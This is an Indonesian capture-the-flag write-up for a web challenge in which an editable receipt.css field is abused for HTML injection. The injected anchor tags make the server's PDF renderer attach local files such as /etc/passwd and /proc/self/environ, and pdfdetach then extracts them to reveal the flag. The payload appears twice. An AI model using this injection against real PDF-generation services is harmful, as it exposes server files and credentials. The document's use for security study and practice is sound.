# Soal 1: Just Print It Kategori Web
# Flag: CIF(26){ca5HieR_7HoU6Ht_css_Was_5aFe_turNs_oU7_1t_r34d5_f146}

## Analisis
Soal ini membuka tautan web yang merupakan platform grosir online dimana ada katalog produk yang bisa dimasukan ke dalam keranjang struk yang bisa di print dalam format pdf. Menariknya, sebelum struk pesanan di print, `receipt.css` dari struknya bisa di modifikasi dengan kotak input dibawahnya. `receipt.css` ini bisa di modifikasi sesuai dengan ketentuan dari webnya di tombol kiri atas (Docs). Tetapi, kemampuan untuk mengubah file `receipt.css` ini membuka vulnerabilitas yang besar untuk di eksploitasi.

## Alasan Metode
Metode yang digunakan untuk mengeksploitasi web ini yaitu dengan menggunakan HTML injection. Alasan kenapa HTML injection digunakan dikarenakan file pdf struknya dibuat/dirender secara server/klien yang mungkin menjadi tempat flagnya berada. HTML injection yang digunakan untuk soal ini merupakan blok kode yang berfungsi untuk memaksa parser atau renderer sisi server/klien agar membaca dan melampirkan file lokal dari sistem file server.

## Langkah Penyelesaian
Untuk mendapatkan flagnya, pertama kita masukan blok kode berikut

```
</style>
<a rel="attachment" href="file:///flag">x</a>
<a rel="attachment" href="file:///flag.txt">x</a>
<a rel="attachment" href="file:///etc/passwd">x</a>
<a rel="attachment" href="file:///proc/self/environ">x</a>
<a rel="attachment" href="file:///proc/self/cmdline">x</a>
```

Setlah dijalankan, jika file .pdf struknya dibuka di dalam struknya sekarang terlihat beberapa tampilan baru yang memiliki tampilan `X` di bagian paling atas dengan warna teksnya biru, ini dikarenakan pada blok code `<style>` mengambil `href` dari file lokal servernya dengan tampilan `X`.

Sekarang, untuk mendapatkan flagnya, tool yang kita gunakan adalah `pdfdetach`. Tool ini digunakan untuk menampilkan file bawaan dari file .pdf receiptnya dan mengambil (download) file bawaannya. Sebagai contoh penggunaann, command yang digunakan untuk mendapatkan flagnya adalah

```
pdfdetach -list receipt.pdf # receipt.pdf hanya contoh
pdfdetach -saveall receipt.pdf
```

Dua command ini akan melakukan dua hal:
1. -list akan menampilkan list semua file yang terbawa dari file .pdfnya
2. -saveall akan mengunduh file bawaan dari .pdfnya tersebut

Setelah pdfdetach dijalankan, file `flag.txt` sudah didapatkan dan bisa dibuka dan dibaca isinya cukup dengan melakukan

```
cat flag.txt
```

Dan flagnya untuk instance kelompok kami adalah `CIF(26){ca5HieR_7HoU6Ht_css_Was_5aFe_turNs_oU7_1t_r34d5_f146}`

## Bukti Pendukung

1. Landing page
![alt text](/assets/tokonota.png)

2. Tampilan struk
![alt text](/assets/contohstruk.png)

3. Panduan styling `receipt.css` dari webnya
![alt text](/assets/webdocs.png)

4. Tampilan struk yang sudah di inject
![alt text](/assets/strukinjected.png)

5. Alur pendapatan flagnya dari pdfdetach
![alt text](/assets/flagstruk.png)

6. Blok kode HTML injection
```
</style>
<a rel="attachment" href="file:///flag">x</a>
<a rel="attachment" href="file:///flag.txt">x</a>
<a rel="attachment" href="file:///etc/passwd">x</a>
<a rel="attachment" href="file:///proc/self/environ">x</a>
<a rel="attachment" href="file:///proc/self/cmdline">x</a>
```

7. Command yang digunakan untuk mendapatkan flagnya
```
cat flag.txt
```

## AI Source
AI yang diguakan untuk menyelesaikan soal ini adalah `Arilo`, tautan chatnya bisa dilihat dibawah

https://arilo.id/s/29ef8ba1-390b-4c47-afeb-72a929005628

## Solver Script
Tidak menggunakan solver script untuk soal ini dikarenakan step pengerjaanya sudah cukup simpel tapi jika ada solver script bagian command
```
pdfdetach -list receipt.pdf # receipt.pdf hanya contoh
pdfdetach -saveall receipt.pdf
```

Memerlukan modifikasi pada bagian `receipt.pdf` untuk menyesuaikan nama struk .pdf yang di download dari webnya.

Untuk blok kode cssnya juga diinput langsung di webnya.